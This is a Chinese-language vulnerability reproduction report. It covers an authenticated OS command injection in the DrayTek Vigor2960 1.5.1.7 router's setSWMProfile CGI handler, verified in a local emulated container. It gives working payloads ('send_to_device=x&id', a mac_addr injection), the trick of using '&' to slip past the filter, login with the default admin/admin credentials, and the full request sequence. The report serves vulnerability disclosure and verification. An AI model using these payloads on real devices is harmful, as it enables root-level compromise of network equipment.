# VULN-swmprofile-cmdinj —— DrayTek Vigor2960 1.5.1.7 认证后 `action=setSWMProfile` 的 `send_to_device` 参数 OS 命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=setSWMProfile` 处理（handler vaddr 0x25828 / file offset 0x1d828）。读 `mac_addr`、`apply_page`、`send_to_device`（都只过弱过滤 0xad38，它把 `; % \` | > 空格 ' " $ TAB LF CR` 换成 `+`、把 `&&` 换成 `++`，**单个 `&` 保留**）；`apply_page == "1"` 分支里先
  `run_command("echo %s | sed 's/-/:/g' ")`（popen 包装 0x16e64，0x258dc），再拼**未加引号**的
  `/etc/init.d/swm web_apply %s %s %s &`（格式串 0x38adc）交给 `system()`（0x25900）；`send_to_device` 是最后一个 `%s`
- 触发机理：`send_to_device=x&id` 终止参数表并追加 shell 命令，注入命令的 stdout 由 CGI 继承、出现在 HTTP 响应正文最前面
- 可观察现象（对照 → 触发）：
  - 对照：`apply_page=1&send_to_device=0`（admin 会话）→ HTTP 200，正文只有两行 JSON 状态（`status -2` 与 `status 0`）
  - 触发：`send_to_device=x&id` → HTTP 200，正文以 `uid=0(root) gid=0(root)` 开头
  - 触发 2：`send_to_device=x&cat</etc/version` → 正文以版本横幅 `Vigor2960\n1.5.1.7_Beta\n1.0\n2026-09-01 20:42:20\n8229` 开头
  - 上下文：`send_to_device=x;id` → 分号被 0xad38 中和，正文只有 JSON
  - 上下文 2：触发 body 不带会话 Cookie → HTTP 200 `status -10`
  - **第二注入点**（补充证据）：`mac_addr=00-11-22-33-44-55&w2p9`（`send_to_device=0`）→ 容器 lighttpd 日志新增 `sh: w2p9: not found`
- 证据（本目录）：
  - `evidence/VULN-swmprofile-cmdinj.pcap` —— 130 帧真实 dumpcap 抓包（sha256 `0a6134ddc3146127d6c95150e1862d25eef4f80d82be3c352f22fdf61c9e1984`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-swmprofile-cmdinj.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**管理员会话**（权限门 `0x1e0d4 > 6`，要求 level > 6；固件出厂默认口令 `admin/admin`，仅本地仿真环境使用）；无会话返回 `status -10`
- 三个参数都必须非空；`send_to_device` 走的是 `apply_page=1` 分支的 `system()`；本次只验证了 `apply_page=1` 分支，**未验证** `apply_page != 1` 分支（`/data/swm/<filename>` 写入 + 0x25a1c 的 `system`）
- 过滤函数 0xad38 只保留单个 `&`：`;` 等被换成 `+`，所以 payload 必须用 `&`（PoC 用 `;id` 做对照）
- 判据是**响应正文里的 `id` 输出与 `/etc/version` 内容**（不是 HTTP 200 本身）
- 第二注入点（`mac_addr` → `popen("echo %s | sed …")`）的证据在容器 lighttpd 日志里（`sh: w2p9: not found`），PoC 仅在能 `docker exec` 读日志时才做这一项；读不到日志时只跳过这一项，不影响 `send_to_device` 的主判据
- `apply_page=1` 分支把 `/etc/init.d/swm web_apply … &` 放到后台跑；本仿真里 `/tmp/swm` 不存在，脚本自身报 `cannot create /tmp/swm/apply_switch: Directory nonexistent`，**不改配置**（与注入无关）
- 注入只做了只读命令（`id`、`cat /etc/version`）和不存在的命令 token（`w2p9`）；未改配置、未持久化
- 本 handler 不崩溃（无 SIGSEGV），本次未涉及
- 明确规定不覆盖：真机；`apply_page != 1` 分支；`send_to_device` 之外的其余参数

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑 vendor lighttpd（mod_cgi 调 `mainfunction.cgi`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`；本次验证实例容器名 `vigor2960-rv2`、宿主端口 18122，验证完 `docker rm -f`
- 容器 lighttpd 日志在 `/fw/tmp/log/lighttpd/lighttpd.out`，可选用途（第二注入点判据），通过本机 `docker exec` 读取
- 与真实设备的差异：qemu-user 仿真；`/tmp/swm` 不存在（脚本自身报错，不影响注入）

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-swmprofile-cmdinj.py" \
     --target http://127.0.0.1:18096 --cve VULN-swmprofile-cmdinj \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

本次实际用的是 `VIGOR_CONTAINER=vigor2960-rv2`、`--target http://127.0.0.1:18122`、`--capture-port 18122`（抓包 filter `tcp port 18122`，见 `evidence/MAP.tsv`）；换端口时把 `--target`、`--capture-port` 与 `VIGOR_CONTAINER` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx VIGOR_CONTAINER=vigor2960-1517 python3 poc/vuln-swmprofile-cmdinj.py --target http://127.0.0.1:18096`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-swmprofile-cmdinj.pcap`，130 帧，19924 字节，sha256 `0a6134ddc3146127d6c95150e1862d25eef4f80d82be3c352f22fdf61c9e1984`
- 本次运行 nonce：`RV-b40d359b4605b77eeb30dfba`（见 `MANIFEST.json`；`grep -ac` 该串在 PCAP 原始字节中出现 8 次，与 8 个请求的 `X-Repro-Nonce` 头一一对应，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18122`，started_at=`2026-12-22T04:00:47Z`，stopped_at=`2026-12-22T04:00:53Z`，tag=`rv-VULN-swmprofile-cmdinj-1797912047-2439931`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-b40d359b4605b77eeb30dfba`
- `MANIFEST.json` verified_at：`2026-12-22T04:00:53Z`
- 复核：`capinfos evidence/VULN-swmprofile-cmdinj.pcap`；`grep -a 'RV-b40d359b4605b77eeb30dfba' evidence/VULN-swmprofile-cmdinj.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，8 个 POST，8 个响应全为 200）：

| 请求帧 | 请求（`POST /cgi-bin/mainfunction.cgi`，解码后 body） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code&rtick=…`（46 B） | 12 | 200，text/plain |
| 22 | `action=login&formusername=YWRtaW4=&formpassword=YWRtaW4=&formcaptcha=bnVsbA==&rtick=…`（105 B） | 26 | 200，`admin` + `Set-Cookie: SESSION_ID_VIGOR=…;path=/` |
| 34 | `action=setSWMProfile&mac_addr=00-11-22-33-44-55&apply_page=1&send_to_device=0&rtick=…`（97 B，带会话，**对照**） | 42 | 200，两行 JSON 状态，无命令输出 |
| 52 | 同上但 `send_to_device=x%3Bid`（102 B，带会话，**`;` 上下文**） | 58 | 200，仅 JSON |
| 68 | 同 52 的触发 body（102 B，**无**会话 Cookie，**未认证上下文**） | 74 | 200，`status -10` |
| 84 | `send_to_device=x%26id`（102 B，带会话，**触发**） | 92 | 200，正文以 `uid=0(root) gid=0(root)` 开头 + JSON |
| 102 | `send_to_device=x%26cat%3C/etc/version`（122 B，带会话，**触发 2**） | 110 | 200，正文以版本横幅开头 + JSON |
| 120 | `mac_addr=00-11-22-33-44-55%26w2p9` + `send_to_device=0`（104 B，带会话，**第二注入点**） | 126 | 200，JSON；容器日志新增 `sh: w2p9: not found` |

### 5.2 关键响应 / 日志

- 对照（`send_to_device=0`）：HTTP 200，正文 `{"response": {"status": -2,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}\n{"response": {"status": 0,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}` —— 无命令输出
- `;id` 上下文：HTTP 200，正文同上两行 JSON —— 分号被 0xad38 换成 `+`，注入不成立
- 未认证上下文：HTTP 200，`{"response": {"status": -10,…}}`
- 触发（`x&id`）：HTTP 200，正文

```
uid=0(root) gid=0(root)
{"response": {"status": -2,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}
{"response": {"status": 0,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}
```

  —— `uid=0(root) gid=0(root)` 是 `id` 的输出，handler 自身不会产生
- 触发 2（`x&cat</etc/version`）：HTTP 200，正文

```
Vigor2960
1.5.1.7_Beta
1.0
2026-09-01 20:42:20
8229
{"response": {"status": -2,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}
{"response": {"status": 0,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}
```

- 第二注入点（`mac_addr=00-11-22-33-44-55&w2p9`）：容器 lighttpd 日志 `docker exec vigor2960-rv2 sh -c 'grep -n "w2p9" /fw/tmp/log/lighttpd/lighttpd.out'` →

```
152:sh: w2p9: not found
173:sh: w2p9: not found
```

  （第 152 行来自本次 verify 之前 PoC 自测的那次请求；第 173 行是 `repro-verify.sh` 这一次。PoC 用行数增量判定，计数 1 → 2。）
- 差异只在 `send_to_device`：只有带 `&` 的请求在正文里出现了命令输出；纯 `0` 与 `;id` 没有

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | 200，body `admin`，带 cookie |
| 对照 | `apply_page=1&send_to_device=0` | 200，只有 JSON，无命令输出 | 200，两行 JSON |
| 上下文 | `send_to_device=x;id` | 分号被过滤，无命令输出 | 200，仅 JSON |
| 上下文 | 触发 body 无会话 Cookie | `status -10` | 200，`status -10` |
| 触发 | `send_to_device=x&id` | 正文出现 `id` 输出 | 200，`uid=0(root) gid=0(root)` + JSON |
| 触发 2 | `send_to_device=x&cat</etc/version` | 正文出现版本横幅 | 200，`Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20 / 8229` |
| 第二注入点 | `mac_addr=00-11-22-33-44-55&w2p9` | 日志新增 `sh: w2p9: not found` | 新增（计数 1→2） |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证其他固件版本
- 只验证了 `apply_page=1` 分支；`apply_page != 1` 分支（`/data/swm/<filename>` + 0x25a1c 的 `system`）未测
- 注入只做了只读命令（`id`、`cat /etc/version`）与不存在的命令 token（`w2p9`）；未做写文件、改配置、持久化等后续利用
- 第二注入点（`mac_addr`）的证据只在容器日志里（`sh: w2p9: not found`），HTTP 正文不体现；读不到容器日志时该项会被跳过（PoC 打印 `[INFO]`），此时只有 `send_to_device` 的判据
- `apply_page=1` 分支的后台脚本在仿真里报 `cannot create /tmp/swm/apply_switch: Directory nonexistent`，因此无法验证该分支对 SWM 配置的实际效果；未做 `swm` 配置的逐字节 diff
- `evidence/VULN-swmprofile-cmdinj.pcap` 里可见对照请求的默认口令 `admin/admin` 的 base64 与会话 Cookie 值（出厂默认、仅本地仿真，非真实设备凭据；Cookie 值不在本报告中出现）
- hunt 阶段证据（sealed JSON、无 PCAP）在 `../draytek_vigor2960_1.5.1.7_hunt4/hunt/findings/VULN-swmprofile-cmdinj.md`；`mac_addr` 第二注入点的补充证据在 `../draytek_vigor2960_1.5.1.7_hunt5/hunt/SUMMARY.md`（VULN-swmprofile-macaddr-popen-extra）

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` handler `setSWMProfile` vaddr 0x25828；`run_command("echo %s | sed 's/-/:/g' ")` → popen 包装 0x16e64（0x258dc）；格式串 `/etc/init.d/swm web_apply %s %s %s &` 0x38adc；`system` 调用 0x25900 / 0x25a1c（`system@plt` 0xa470）；过滤函数 0xad38；文件名检查 0xec50；会话门 0x1e0d4
- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
- 同一固件同类的其他命令注入复现：`REPORT-VULN-swmgroup-cmdinj.md`、`REPORT-VULN-settabledetail-pptpif-cmdinj.md`、`REPORT-VULN-ldap-search-dn-cmdinj.md`
